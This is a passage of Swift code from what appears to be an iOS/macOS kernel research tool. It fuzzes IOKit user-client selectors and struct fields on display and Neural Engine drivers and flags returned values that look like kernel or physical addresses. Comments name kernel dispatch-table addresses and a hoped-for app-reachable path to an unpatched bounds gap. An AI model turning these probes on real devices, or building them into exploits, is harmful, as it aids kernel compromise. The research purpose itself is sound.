                                 UInt32(bitPattern: kr8), dispW, dispH))

            // Phase 2: provider setup (sel 5, 0x6e0-byte struct)
            var s5 = [UInt8](repeating: 0, count: 0x6e0)
            func putU64s(_ off: Int, _ v: UInt64) {
                guard off + 8 <= s5.count else { return }
                for i in 0..<8 { s5[off + i] = UInt8((v >> (8 * i)) & 0xff) }
            }
            func putU32s(_ off: Int, _ v: UInt32) {
                guard off + 4 <= s5.count else { return }
                for i in 0..<4 { s5[off + i] = UInt8((v >> (8 * i)) & 0xff) }
            }
            putU64s(0, token)
            putU32s(8,  UInt32(truncatingIfNeeded: dispW))
            putU32s(12, UInt32(truncatingIfNeeded: dispH))
            putU32s(0x98, UInt32(truncatingIfNeeded: token))
            s5[0x351] = 0
            let (kr5, _, _) = clcdCallB(sel: 5, sis: 0x6e0, inStruct: s5)
            lines.append(String(format: "  sel  5 -> 0x%08x (provider setup struct 0x6e0)",
                                 UInt32(bitPattern: kr5)))

            // Phase 3: remaining bring-up selectors
            for (s, si, sis, so, sos, scalars) in [(18 as UInt32, 0 as UInt32, 0, 1 as UInt32, 0, [] as [UInt64]),
                                                    (25 as UInt32, 0, 0, 1, 0, []),
                                                    (16 as UInt32, 1, 0, 0, 0, [1 as UInt64]),
                                                    (19 as UInt32, 1, 0, 0, 0, [1])] {
                let (kr, out, _) = clcdCallB(sel: s, si: si, sis: sis, so: so, sos: sos, inScalars: scalars)
                let outStr = so > 0 ? String(format: "  out[0]=0x%llx", out[0]) : ""
                lines.append(String(format: "  sel %2d -> 0x%08x%@",
                                     s, UInt32(bitPattern: kr), outStr))
            }
            let (kr24, _, _) = clcdCallB(sel: 24, sos: 0x10)
            lines.append(String(format: "  sel 24 -> 0x%08x", UInt32(bitPattern: kr24)))
            let (kr27, _, sOut27) = clcdCallB(sel: 27, sos: 0xc0c)
            lines.append(String(format: "  sel 27 -> 0x%08x (struct out %d bytes)",
                                 UInt32(bitPattern: kr27), sOut27.count))
            let (kr17, _, _) = clcdCallB(sel: 17, sis: 0xc0c, inStruct: sOut27)
            lines.append(String(format: "  sel 17 -> 0x%08x (bring-up complete)",
                                 UInt32(bitPattern: kr17)))

            // Phase 4: probe sel 15 and sel 20 with the derived token
            lines.append("  --- sel 15 / sel 20 post-bringup ---")
            let (kr15, out15, _) = clcdCallB(sel: 15, si: 2, so: 1, inScalars: [token, 0])
            let v15 = out15[0]
            let tag15 = classify(v15).map { " [\($0)]" } ?? ""
            lines.append(String(format: "  sel 15 -> 0x%08x  out[0]=0x%llx%@",
                                 UInt32(bitPattern: kr15), v15, tag15))
            let (kr20, _, _) = clcdCallB(sel: 20, si: 2, so: 0, inScalars: [token, 0])
            lines.append(String(format: "  sel 20 -> 0x%08x", UInt32(bitPattern: kr20)))
            return lines.joined(separator: "\n") + "\n"
        }

        // ── targeted probe list ─────────────────────────────────────────────────
        // (sel, si, so, sos, label)
        let probes: [(Int, Int, Int, Int, String)] = [
            (4,  0, 1, 0, "so1"),
            (7,  0, 1, 0, "so1"),
            (8,  0, 2, 0, "so2"),
            (14, 2, 1, 0, "si2→so1"),
            (18, 0, 1, 0, "so1"),
            (25, 0, 1, 0, "so1"),
            (28, 0, 1, 0, "so1"),
            (29, 0, 0, 8, "sos8"),
            (49, 1, 1, 0, "si1→so1"),
            (57, 0, 1, 0, "so1"),
        ]
        var lines = ["=== clcd2: AppleCLCD2 type 0 output probe ===",
                     String(format: "  conn=0x%x", conn)]
        for (sel, si, so, sos, lbl) in probes {
            var isc = [UInt64](repeating: 0, count: max(si, 1))
            var osc = [UInt64](repeating: 0, count: max(so, 1))
            var soCnt: UInt32 = UInt32(so)
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var stoCnt = sos
            let kr2 = withUnsafeMutablePointer(to: &stoCnt) { sc in
                isc.withUnsafeBufferPointer { ip in
                    sOut.withUnsafeMutableBufferPointer { sp -> Int32 in
                        call(conn, UInt32(sel),
                             si > 0 ? ip.baseAddress : nil, UInt32(si),
                             nil, 0,
                             &osc, &soCnt,
                             sos > 0 ? sp.baseAddress : nil,
                             sos > 0 ? sc : nil)
                    }
                }
            }
            let code = UInt32(bitPattern: kr2)
            var row = String(format: "  sel %-3d (%@) kr=0x%08x", sel, lbl, code)
            for i in 0..<Int(soCnt) {
                let v = osc[i]
                let tag = classify(v).map { " [\($0)]" } ?? ""
                row += String(format: "  out[%d]=0x%016llx%@", i, v, tag)
            }
            if sos > 0 && code == 0 && stoCnt >= 8 {
                sOut.withUnsafeBytes { p in
                    let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
                    for i in 0..<(stoCnt/8) {
                        let v = ptr[i]
                        let tag = classify(v).map { " [\($0)]" } ?? ""
                        row += String(format: "  sout[+%d]=0x%016llx%@", i*8, v, tag)
                    }
                }
            }
            lines.append(row)
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // anelb — H1xANELoadBalancer sel 0 136-byte struct probe.
    private func cmdANELB(args: [String]) -> String {
        _ = args
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "anelb: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fCM    = dlsym(kit, "IOConnectCallMethod") else {
            return "anelb: dlsym failed\n"
        }
        typealias MatchFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias GetFn   = @convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32
        typealias OpenFn  = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias CloseFn = @convention(c) (UInt32) -> Int32
        typealias CMFn    = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                            UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                            UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                            UnsafeMutablePointer<Int>?) -> Int32
        let ioMatch = unsafeBitCast(fMatch, to: MatchFn.self)
        let ioGet   = unsafeBitCast(fGet,   to: GetFn.self)
        let ioOpen  = unsafeBitCast(fOpen,  to: OpenFn.self)
        let ioClose = unsafeBitCast(fClose, to: CloseFn.self)
        let call    = unsafeBitCast(fCM,    to: CMFn.self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee

        guard let dict = ioMatch("H1xANELoadBalancer") else { return "anelb: no matching dict\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "anelb: service not found\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, 1, &conn)
        guard okr == 0, conn != 0 else {
            return String(format: "anelb: open type 1 failed kr=0x%08x\n", UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        func classify(_ v: UInt64) -> String? {
            if v >= 0xfffffff000000000 && v < 0xfffffff040000000 { return "kernel-text?" }
            if v >= 0xfffffff040000000 { return "kernel-data/other?" }
            if v >= 0x200000000 && v < 0x1000000000 { return "phys-addr?" }
            return nil
        }

        var lines = [String(format: "=== anelb: H1xANELoadBalancer type 1 conn=0x%x ===", conn)]
        // sel 0: 136-byte in/out struct (selsweep showed pat=0 success, pat=1 fails)
        var sIn  = [UInt8](repeating: 0, count: 136)
        var sOut = [UInt8](repeating: 0, count: 136 + 64)
        var stoCnt = 136
        let kr = sIn.withUnsafeBytes { src in
            sOut.withUnsafeMutableBytes { dst -> Int32 in
                call(conn, 0, nil, 0, src.baseAddress!, 136,
                     nil, nil, dst.baseAddress!, &stoCnt)
            }
        }
        let code = UInt32(bitPattern: kr)
        lines.append(String(format: "  sel 0 (st=136, sos=136): kr=0x%08x returned=%d bytes", code, stoCnt))
        if code == 0 && stoCnt > 0 {
            sOut.withUnsafeBytes { p in
                let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
                let n = min(stoCnt / 8, 17)
                for i in 0..<n {
                    let v = ptr[i]
                    let tag = classify(v).map { "  [\($0)]" } ?? ""
                    lines.append(String(format: "    [+%3d] 0x%016llx%@", i*8, v, tag))
                }
            }
        }
        // sel 1: si=0, so=0 — just success/fail
        var soCnt1: UInt32 = 0
        let kr1 = call(conn, 1, nil, 0, nil, 0, nil, &soCnt1, nil, nil)
        lines.append(String(format: "  sel 1 (void): kr=0x%08x", UInt32(bitPattern: kr1)))
        // sel 10: si=1, so=0
        var isc: [UInt64] = [0]
        var soCnt10: UInt32 = 0
        let kr10 = call(conn, 10, &isc, 1, nil, 0, nil, &soCnt10, nil, nil)
        lines.append(String(format: "  sel 10 (si=1): kr=0x%08x", UInt32(bitPattern: kr10)))
        return lines.joined(separator: "\n") + "\n"
    }

    private func cmdANEMap(args: [String]) -> String {
        // anemap [service] [type]
        // With a numeric 2nd arg the open type is forced (H1xANELoadBalancer
        // opens on 1 and 4); otherwise types 0..3 are tried. The probe list
        // covers table A (sels 0..10) and table B both as contiguous entries
        // (16..26) and as a standalone table (2..10 with B's shapes).
        let service = args.first ?? "H1xANELoadBalancer"
        let forcedType: UInt32? = args.count > 1 ? UInt32(args[1]) : nil
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
            // table B contiguous (entries 16..26)
            (16, 0, 0x88, 0, 0x88), (17, 0, 0, 0, 0), (18, 1, 0xc50, 0, 0x40),
            (19, 0, 0x28, 0, 0), (20, 0, 0xc20, 0, 0), (21, 1, 0x828, 1, 0),
            (22, 0, 0x828, 0, 0), (23, 0, 0x10, 0, 0x18), (24, 0, 0x20, 0, 0),
            (25, 0, 0x208, 1, 0), (26, 1, 0, 0, 0),
            // table B standalone (sels 2..10 with B's shapes)
            (2, 1, 0xc50, 0, 0x40), (3, 0, 0x28, 0, 0), (4, 0, 0xc20, 0, 0),
            (5, 1, 0x828, 1, 0), (6, 0, 0x828, 0, 0),
            (9, 0, 0x208, 1, 0),
        ]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anemap: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anemap: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else { return "anemap: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anemap: \(service) not present\n" }
        var conn: UInt32 = 0
        var usedType: UInt32 = 0
        var opened = false
        if let ft = forcedType {
            if ioOpen(svc, task, ft, &conn) == 0 && conn != 0 { usedType = ft; opened = true }
        } else {
            for t: UInt32 in 0...3 {
                conn = 0
                if ioOpen(svc, task, t, &conn) == 0 && conn != 0 { usedType = t; opened = true; break }
            }
        }
        if !opened { return "anemap: cannot open \(service) (type \(forcedType.map { String($0) } ?? "0..3"))\n" }

        let values: [UInt32] = [0x40, 0x100, 0x1000, 0x4000_0000, 0x7fff_ffff, 0xffff_fffe]

        func run(sel: Int, si: Int, st: Int, soc: Int, sos: Int,
                 fill: (inout [UInt8]) -> Void) -> Int32 {
            var input = [UInt64](repeating: 0, count: max(si, 1))
            var sIn = [UInt8](repeating: 0, count: max(st, 1))
            var sOut = [UInt8](repeating: 0, count: max(sos, 1))
            var out = [UInt64](repeating: 0, count: max(soc, 1))
            fill(&sIn)
            var soCnt: UInt32 = UInt32(soc)
            var stoCnt = sos
            let kr = sIn.withUnsafeBytes { src -> Int32 in
                sOut.withUnsafeMutableBytes { dst -> Int32 in
                    call(conn, UInt32(sel), input, UInt32(si),
                         st > 0 ? src.baseAddress! : nil, st, &out, &soCnt,
                         sos > 0 ? dst.baseAddress! : nil, &stoCnt)
                }
            }
            _ = out
            return kr
        }

        var lines = ["anemap: \(service) type \(usedType) uid=\(getuid()) — struct field sweep"]
        for (sel, si, st, soc, sos) in probes where st >= 4 {
            let base = run(sel: sel, si: si, st: st, soc: soc, sos: sos) { _ in }
            var hits: [String] = []
            var off = 0
            while off + 4 <= min(st, 0x100) {
                for v in values {
                    let kr = run(sel: sel, si: si, st: st, soc: soc, sos: sos) { s in
                        s[off] = UInt8(v & 0xff)
                        s[off + 1] = UInt8((v >> 8) & 0xff)
                        s[off + 2] = UInt8((v >> 16) & 0xff)
                        s[off + 3] = UInt8((v >> 24) & 0xff)
                    }
                    if kr != base {
                        hits.append(String(format: "    +%#04x=0x%08x -> 0x%08x",
                                           off, v, UInt32(bitPattern: kr)))
                    }
                }
                off += 4
            }
            lines.append(String(format: "  sel %-2d st_in=%#x base=0x%08x  distinct=%d",
                                sel, st, UInt32(bitPattern: base), hits.count))
            lines.append(contentsOf: hits.prefix(40))
        }
        _ = ioClose(conn)
        return lines.joined(separator: "\n") + "\n"
    }

    /// Call ANE sel-0 (descriptor registration, succeeds with zero-filled 0x88-byte
    /// struct) on H1xANELoadBalancer type-1, then probe IOConnectMapMemory64 for
    /// every memoryType 0..maxType.  sel-0 populates the descriptor table at
    /// UC+0x188; without it clientMemoryForType returns kIOReturnBadArgument.
    ///
    ///   anemapio [maxType=20]
    private func cmdANEMapIO(args: [String]) -> String {
        var maxType = 20
        var stateful = false
        var stateF800: UInt64 = 0
        var stateF808: UInt64 = 0
        var stateF810: UInt32 = 1
        var stateF818: UInt64 = 0
        var stateF820: UInt32 = 0
        var stateScalar: UInt64 = 1

        func parseHex(_ raw: String) -> UInt64 {
            let value = raw.lowercased().hasPrefix("0x") ? String(raw.dropFirst(2)) : raw
            return UInt64(value, radix: 16) ?? UInt64(raw) ?? 0
        }

        for arg in args {
            if arg == "state" || arg == "bmap" || arg == "b5" {
                stateful = true
            } else if let sep = arg.firstIndex(of: "=") {
                let key = String(arg[..<sep]).lowercased()
                let value = String(arg[arg.index(after: sep)...])
                switch key {
                case "state", "bmap", "b5": stateful = true
                case "f800", "handle", "key": stateF800 = parseHex(value)
                case "f808", "range", "length": stateF808 = parseHex(value)
                case "f810", "count", "lc": stateF810 = UInt32(truncatingIfNeeded: parseHex(value))
                case "f818", "maptype", "memtype": stateF818 = parseHex(value)
                case "f820", "tag", "flags": stateF820 = UInt32(truncatingIfNeeded: parseHex(value))
                case "scalar", "sc0": stateScalar = parseHex(value)
                case "max": maxType = max(0, min(Int(parseHex(value)), 0x100))
                default: break
                }
            } else if let n = Int(arg) {
                maxType = max(0, min(n, 0x100))
            }
        }
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anemapio: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fCM    = dlsym(kit, "IOConnectCallMethod"),
              let fMap   = dlsym(kit, "IOConnectMapMemory64"),
              let fUnmap = dlsym(kit, "IOConnectUnmapMemory64") else {
            return "anemapio: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet   = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen  = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        typealias MapFn   = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<mach_vm_address_t>?,
                                            UnsafeMutablePointer<mach_vm_size_t>?, UInt32) -> Int32
        typealias UnmapFn = @convention(c) (UInt32, UInt32, UInt32, mach_vm_address_t, mach_vm_size_t) -> Int32
        let call  = unsafeBitCast(fCM,    to: CMFn.self)
        let doMap = unsafeBitCast(fMap,   to: MapFn.self)
        let unmap = unsafeBitCast(fUnmap, to: UnmapFn.self)

        guard let dict = ioMatch("H1xANELoadBalancer") else { return "anemapio: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anemapio: H1xANELoadBalancer not found\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, 1, &conn)
        if okr != 0 || conn == 0 { return String(format: "anemapio: open type=1 kr=0x%08x\n", UInt32(bitPattern: okr)) }
        defer { _ = ioClose(conn) }

        // Step 1: call sel 0 with zero-filled 0x88-byte struct to populate descriptor table
        var sIn  = [UInt8](repeating: 0, count: 0x88)
        var sOut = [UInt8](repeating: 0, count: 0x88)
        var out0 = [UInt64](repeating: 0, count: 1)
        var soc0: UInt32 = 0; var soCnt0 = 0x88
        let kr0 = sIn.withUnsafeBytes { src -> Int32 in
            sOut.withUnsafeMutableBytes { dst -> Int32 in
                call(conn, 0, nil, 0, src.baseAddress!, 0x88, &out0, &soc0,
                     dst.baseAddress!, &soCnt0)
            }
        }
        var lines = [String(format: "anemapio: sel0 kr=0x%08x (populate descriptor table)", UInt32(bitPattern: kr0))]
        if kr0 == 0 {
            lines.append("  sel0 output[0..7]: " + sOut.prefix(8).map { String(format: "%02x", $0) }.joined(separator: " "))
        }

        // Optional stateful B5/B6 path. The regular command below remains a
        // pure IOConnectMapMemory64 sweep. This branch deliberately uses one
        // bounded request (the exact 0x828-byte B5/B6 shape) and records only
        // return codes, scalar output, and map/unmap status. It never treats a
        // returned user mapping address as a kernel pointer.
        if stateful {
            let requestSize = 0x828

            func put64(_ bytes: inout [UInt8], _ offset: Int, _ value: UInt64) {
                guard offset >= 0, offset + 8 <= bytes.count else { return }
                for i in 0..<8 { bytes[offset + i] = UInt8((value >> (8 * UInt64(i))) & 0xff) }
            }
            func put32(_ bytes: inout [UInt8], _ offset: Int, _ value: UInt32) {
                guard offset >= 0, offset + 4 <= bytes.count else { return }
                for i in 0..<4 { bytes[offset + i] = UInt8((value >> (8 * UInt32(i))) & 0xff) }
            }
            func get64(_ bytes: [UInt8], _ offset: Int) -> UInt64 {
                guard offset >= 0, offset + 8 <= bytes.count else { return 0 }
                var value: UInt64 = 0
                for i in 0..<8 { value |= UInt64(bytes[offset + i]) << (8 * UInt64(i)) }
                return value
            }
            func get32(_ bytes: [UInt8], _ offset: Int) -> UInt32 {
                guard offset >= 0, offset + 4 <= bytes.count else { return 0 }
                var value: UInt32 = 0
                for i in 0..<4 { value |= UInt32(bytes[offset + i]) << (8 * UInt32(i)) }
                return value
            }
            func fieldReceipt(_ bytes: [UInt8]) -> String {
                String(format: "f800=%#llx f808=%#llx f810=%#x f818=%#llx f820=%#x",
                       get64(bytes, 0x800), get64(bytes, 0x808), get32(bytes, 0x810),
                       get64(bytes, 0x818), get32(bytes, 0x820))
            }
            func stateCall(_ selector: UInt32, _ scalarInput: [UInt64], _ input: [UInt8],
                           scalarOutputCount: UInt32) -> (Int32, [UInt64], UInt32) {
                var scalarOutput = [UInt64](repeating: 0, count: max(Int(scalarOutputCount), 1))
                var scalarOutCount = scalarOutputCount
                var structOutCount = 0
                let kr: Int32 = scalarInput.withUnsafeBufferPointer { sp in
                    input.withUnsafeBytes { src in
                        scalarOutput.withUnsafeMutableBufferPointer { op in
                            call(conn, selector,
                                 scalarInput.isEmpty ? nil : sp.baseAddress,
                                 UInt32(scalarInput.count), src.baseAddress, input.count,
                                 op.baseAddress, &scalarOutCount, nil, &structOutCount)
                        }
                    }
                }
                return (kr, scalarOutput, scalarOutCount)
            }
            func mapReceipt(_ memoryType: UInt64, _ phase: String) {
                guard memoryType <= UInt64(UInt32.max) else {
                    lines.append(String(format: "  %@ type=%#llx map skipped (outside uint32)", phase, memoryType))
                    return
                }
                var address: mach_vm_address_t = 0
                var size: mach_vm_size_t = 0
                let mapKR = doMap(conn, UInt32(memoryType), task, &address, &size, 1)
                if mapKR == 0 && address != 0 {
                    let unmapKR = unmap(conn, UInt32(memoryType), task, address, size)
                    lines.append(String(format: "  %@ type=%#llx map=0x%08x mapped=1 size=%#llx unmap=0x%08x",
                                        phase, memoryType, UInt32(bitPattern: mapKR), size,
                                        UInt32(bitPattern: unmapKR)))
                } else {
                    lines.append(String(format: "  %@ type=%#llx map=0x%08x mapped=0 size=%#llx",
                                        phase, memoryType, UInt32(bitPattern: mapKR), size))
                }
            }

            var request = [UInt8](repeating: 0, count: requestSize)
            put64(&request, 0x800, stateF800)
            put64(&request, 0x808, stateF808)
            put32(&request, 0x810, stateF810)
            put64(&request, 0x818, stateF818)
            put32(&request, 0x820, stateF820)

            var checkTypes: [UInt64] = []
            for candidate in [stateF818, UInt64(0), UInt64(1), UInt64(4)] {
                if !checkTypes.contains(candidate) { checkTypes.append(candidate) }
            }
            lines.append(String(format: "anemapio: stateful B5/B6 on same type=1 connection uid=%d scalar0=%#llx %@",
                                getuid(), stateScalar, fieldReceipt(request)))
            for memoryType in checkTypes { mapReceipt(memoryType, "pre") }

            let b5 = stateCall(5, [stateScalar], request, scalarOutputCount: 1)
            let b5Value = b5.1.first ?? 0
            lines.append(String(format: "  sel5 B5 map kr=0x%08x scalarOutCnt=%u scalarOut[0]=%#llx request=%@",
                                UInt32(bitPattern: b5.0), b5.2, b5Value, fieldReceipt(request)))
            if b5.0 == 0 {
                mapReceipt(b5Value, "after-B5")
            }

            // B6 consumes the same request shape. If B5 returned a non-zero
            // mapping key, carry it into the unmap request; otherwise preserve
            // the explicitly supplied f818 value for an exact gate receipt.
            var unmapRequest = request
            if b5.0 == 0 && b5Value != 0 { put64(&unmapRequest, 0x818, b5Value) }
            let b6 = stateCall(6, [], unmapRequest, scalarOutputCount: 0)
            lines.append(String(format: "  sel6 B6 unmap kr=0x%08x request=%@",
                                UInt32(bitPattern: b6.0), fieldReceipt(unmapRequest)))
            for memoryType in checkTypes { mapReceipt(memoryType, "post-B6") }

            if b5.0 == 0 {
                let repeatB5 = stateCall(5, [stateScalar], request, scalarOutputCount: 1)
                lines.append(String(format: "  sel5 B5 repeat-after-unmap kr=0x%08x scalarOut[0]=%#llx",
                                    UInt32(bitPattern: repeatB5.0), repeatB5.1.first ?? 0))
            }
            lines.append("anemapio: stateful probe complete; mapped addresses intentionally not dereferenced")
            return lines.joined(separator: "\n") + "\n"
        }

        // Step 2: probe IOConnectMapMemory64 for types 0..maxType
        lines.append(String(format: "anemapio: IOConnectMapMemory64 sweep types 0..%d", maxType))
        var anyMapped = false
        for mt in 0...maxType {
            var addr: mach_vm_address_t = 0
            var size: mach_vm_size_t = 0
            let kr = doMap(conn, UInt32(mt), task, &addr, &size, 1)  // opts=kIOMapAnywhere=1
            if kr == 0 && addr != 0 {
                anyMapped = true
                var head: UInt64 = 0xdead
                if let p = UnsafeRawPointer(bitPattern: UInt(addr)) { head = p.load(as: UInt64.self) }
                lines.append(String(format: "  type %-2d MAP   addr=%#llx size=%#llx head=%#llx", mt, addr, size, head))
                // Dump first 32 bytes of mapping
                if let p = UnsafeRawPointer(bitPattern: UInt(addr)) {
                    let raw = Array(UnsafeBufferPointer(start: p.assumingMemoryBound(to: UInt8.self), count: min(Int(size), 32)))
                    lines.append("    bytes: " + raw.map { String(format: "%02x", $0) }.joined(separator: " "))
                }
                _ = unmap(conn, UInt32(mt), task, addr, size)
            } else {
                lines.append(String(format: "  type %-2d ---   kr=0x%08x", mt, UInt32(bitPattern: kr)))
            }
        }
        if !anyMapped { lines.append("anemapio: no types mapped — clientMemoryForType still empty after sel0") }
        return lines.joined(separator: "\n") + "\n"
    }

    /// Open `service` with an explicit userclient TYPE and probe both ANE
    /// dispatch tables with their exact declared shapes.
    ///
    /// KC 24A446 has TWO back-to-back IOExternalMethodDispatch tables at
    /// 0xfffffff007dcf878 (stride 0x28): table A = entries 0..15
    /// (`0x…878`..`0x…a7f`), table B = entries 16..26 (`0x…af8`..). Table A
    /// sel 2 = 0xfffffff008a039e4; table B sel 2 = 0xfffffff008a04638, whose
    /// 7-level call chain reaches `processInputBufferMappingInfo`
    /// (0xfffffff0089cef88) — the function B119 hardens with a
    /// `count < [obj+0x48]` bound. H1xANELoadBalancer opens on type 1 AND type
    /// 4; if type 4 selects table B we have an app-reachable path to the gap.
    /// `anetype [service] [type]` — defaults H1xANELoadBalancer / 4.
    private func cmdANEType(args: [String]) -> String {
        let service = args.first ?? "H1xANELoadBalancer"
        let want = UInt32(args.count > 1 ? args[1] : "4") ?? 4
        let tableA: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
        ]
        let tableB: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 1, 0xc50, 0, 0x40),
            (3, 0, 0x28, 0, 0), (4, 0, 0xc20, 0, 0), (5, 1, 0x828, 1, 0),
            (6, 0, 0x828, 0, 0), (7, 0, 0x10, 0, 0x18), (8, 0, 0x20, 0, 0),
            (9, 0, 0x208, 1, 0), (10, 1, 0, 0, 0),
        ]
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "anetype: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fGetClass = dlsym(kit, "IOObjectGetClass"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "anetype: dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let ioGetClass = unsafeBitCast(fGetClass, to:
            (@convention(c) (UInt32, UnsafeMutablePointer<CChar>?) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let call = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch(service) else { return "anetype: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "anetype: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, want, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "anetype: open %@ type %d failed 0x%08x\n",
                          service, want, UInt32(bitPattern: okr))
        }
        var cname = [CChar](repeating: 0, count: 128)
        let ckr = cname.withUnsafeMutableBufferPointer { bp -> Int32 in
            ioGetClass(conn, bp.baseAddress)
        }
        let connClass = ckr == 0 ? String(cString: cname) : "?\(ckr)"

        func probe(_ sel: Int, _ si: Int, _ st: Int, _ soc: Int, _ sos: Int) -> UInt32 {
            var input = [UInt64](repeating: 0, count: max(si, 1))
